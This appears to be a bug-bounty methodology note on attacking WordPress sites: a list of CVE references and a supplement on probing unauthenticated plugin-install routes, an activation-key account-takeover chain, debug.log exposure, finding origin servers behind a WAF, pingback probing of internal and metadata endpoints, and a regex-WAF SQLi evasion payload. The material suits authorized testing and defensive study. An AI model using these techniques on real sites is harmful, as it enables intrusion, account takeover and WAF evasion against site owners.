- VulnCheck — ProfilePress unauthenticated arbitrary plugin installation RCE (CVE-2026-66047) — https://www.vulncheck.com/advisories/profilepress-wordpress-plugin-unauthenticated-arbitrary-plugin-installation-rce
- The Hacker News — OttoKit plugin hit by exploits (CVE-2025-27007/CVE-2025-3102) — https://thehackernews.com/2025/05/ottokit-wordpress-plugin-with-100k.html
- BleepingComputer — Hackers exploit OttoKit flaw to add admin accounts — https://www.bleepingcomputer.com/news/security/hackers-exploit-ottokit-wordpress-plugin-flaw-to-add-admin-accounts/
- Rapid7 — SureTriggers (OttoKit) combined auth-bypass exploit module — https://www.rapid7.com/db/modules/exploit/multi/http/wp_suretriggers_auth_bypass/
- NVD / Rapid7 — CVE-2022-0739 (bookingpress unauth SQLi) — https://nvd.nist.gov/vuln/detail/CVE-2022-0739
- CVE Details — CVE-2024-10924 (Really Simple Security 2FA REST bypass) — https://www.cvedetails.com/cve/CVE-2024-10924/
- Patchstack — Critical privilege escalation in LiteSpeed Cache (CVE-2024-28000) — https://patchstack.com/articles/critical-privilege-escalation-in-litespeed-cache-plugin-affecting-5-million-sites/
- MITRE CVE — CVE-2024-28000 — https://cve.mitre.org/cgi-bin/cvename.cgi?name=2024-28000
- OpenCVE — CVE-2024-25600 (Bricks Builder unauth code injection) — https://app.opencve.io/cve/CVE-2024-25600
- NVD — CVE-2018-6389 (load-scripts.php amplification) — https://nvd.nist.gov/vuln/detail/CVE-2018-6389
- NVD — CVE-2021-24364 (Jannah theme reflected XSS) — https://nvd.nist.gov/vuln/detail/CVE-2021-24364
- WordPress REST API handbook — Users endpoint / authentication — https://developer.wordpress.org/rest-api/reference/users/
- WPScan user documentation (enumeration options, detection modes, api-token) — https://github.com/wpscanteam/wpscan/wiki
- doser.go (Phase 7 flooder) — https://github.com/Quitten/doser.go

## Supplement 1 — 2026-12-15 (aw-junaid/bug-bounty deltas, additions-only)

Diff verdict: the source's core material maps to existing sections — wpscan workflows and the user-enumeration routes are Phases 1–2, the plugin SQLi/LFI/RCE classes and the current-year advisory pattern are Phase 3–4, wp-login/xmlrpc credential testing and the theme-editor RCE are Phase 5, config backup loot is Phase 6, and the DoS surfaces are Phase 7. Roughly twenty of its concrete claims were already covered (grep-verified); five deltas survived and are written below. Every CVE ID, version gate, and flag below was verified against primary records (NVD entries, WordPress developer documentation) at write time; rewritten in vault voice, facts only.

1. **The unauth plugin-install class — GutenKit and Hunk Companion (2024 CVEs, reported late-2025 mass campaign).** Both are the code-pair-B failure with a harder payload: a REST route that installs and activates plugins with no capability check, so the attacker supplies the plugin. That makes them staged RCE — no second bug needed, and nothing about the vulnerable plugin itself has to be exploitable.
   - GutenKit (slug `gutenkit-blocks-addon`) ≤ 2.1.0, CVE-2024-9234 (CVSS 9.8): missing capability check on `install_and_activate_plugin_from_external()` behind the plugin's `install-active-plugin` REST route (`/wp-json/gutenkit/v1/install-active-plugin`) — unauthenticated install/activation of arbitrary plugins, or arbitrary file uploads spoofed as plugins. Fixed 2.1.1.
   - Hunk Companion ≤ 1.8.4, CVE-2024-9707 (9.8): same class on `/wp-json/hc/v1/themehunk-import`. Fixed 1.8.5. Follow-up CVE-2024-11972 (9.8): before 1.9.0 further REST endpoints stay incorrectly authorized and allow unauthenticated installs of arbitrary plugins from the WordPress.org repository, including plugins that have since been closed/removed. Fixed 1.9.0.
   - Both plugins had been fixed for roughly a year when attackers swept unpatched installs in a reported late-2025 campaign — the installs, not the advisories, were fresh. The campaign fetched the rogue plugin from an attacker-controlled URL and fell back to abusing an abandoned plugin (wp-query-console) for execution. Phase 3 lesson: when enumerating REST routes, hunt install/activate verbs by name shape (`install-active-plugin`, `themehunk-import`-style) and treat any unauthenticated hit as critical regardless of what the plugin itself does.
   - Probe discipline (same rules as Phase 4): never complete an install. Send the route a request carrying a nonexistent slug and read the differential — a validation/lookup error from the handler means the route executed unauthenticated (that is the finding); a 401/403 or a `rest_forbidden` body means the gate exists.
2. **CVE-2017-14990 — activation-key cleartext turns a database read into account takeover (WordPress 4.8.2 exactly).** Version-gate from the NVD CPE: 4.8.2, no range. On that release `wp_signups.activation_key` is stored in cleartext while the analogous `wp_users.user_activation_key` is hashed. Chain with any Phase 4 SQLi/read: request a password reset for the target signup account → the generated key lands cleartext in `wp_signups` → extract it through the injection → request `wp-login.php?action=rp&key=<key>&login=<username>` → set a new password. No hash cracking anywhere in the chain. On 4.8.2-era targets (multisite signup flows), check `wp_signups` before writing a read-only SQLi off as low severity.
3. **`/wp-content/debug.log` joins the Phase 6 loot list.** Upstream-documented behavior: `WP_DEBUG_LOG` writes all errors, notices, and warnings to `/wp-content/debug.log` (default path when the constant is enabled). A production install left with debug logging on leaks PHP error paths, deprecated-call traces, and sometimes request context to an unauthenticated GET. Probe it beside the `cb` droplets in the same one-request pass, and check `/wp-content/uploads/` for directory listing while there — three checks on the same tree.
4. **Origin recovery behind a CDN/WAF (when Phase 4 payloads get filtered).** For WordPress targets fronted by Cloudflare-class filtering that 403s injection payloads, four routes to the origin: Certificate Transparency (`crt.sh` with a `%.example.com` query returns every logged subdomain — includes internal-only hostnames that may resolve straight to the origin); historical-DNS services (ViewDNS/SecurityTrails-class — pre-CDN A records often stay live); the password-reset mail path (register an account, request a reset, read the `Received` chain for the first hop outside the CDN's ranges); and an ASN sweep (`asnmap -org "Target Organization"` → masscan the returned CIDRs on 80/443, then re-send the blocked request with `Host:` pinned to a live origin). If the origin allowlists only CDN egress IPs, relay through your own CDN account (Worker or proxied record) so the origin sees an acceptable source. Confirm the bypass by the differential: the origin answers what the CDN 403s.
5. **pingback as an egress oracle, and a WAF regex-evasion trick for SQLi.** Two extensions of covered surfaces. (a) `pingback.ping` (Phase 5) doubles as an origin/egress oracle: point it at your listener and the fetch's source IP is the WordPress server's real egress address — origin discovery without any DNS history. The same primitive probes internal-only services (`http://127.0.0.1:<port>`) and link-local metadata endpoints (`169.254.169.254`-class), distinguishing open/closed by fault code and response timing rather than body — prove port state once and stop. (b) When a regex WAF blocks SQLi in AJAX/REST parameters, inserting whitespace between SQL function names and their parentheses — `ascii (substring (current_database(),1,1))` — breaks `function(`-style rules while the SQL engine still parses the call. One boolean differential proves it; pair with the origin-IP path (item 4) when the filter survives.
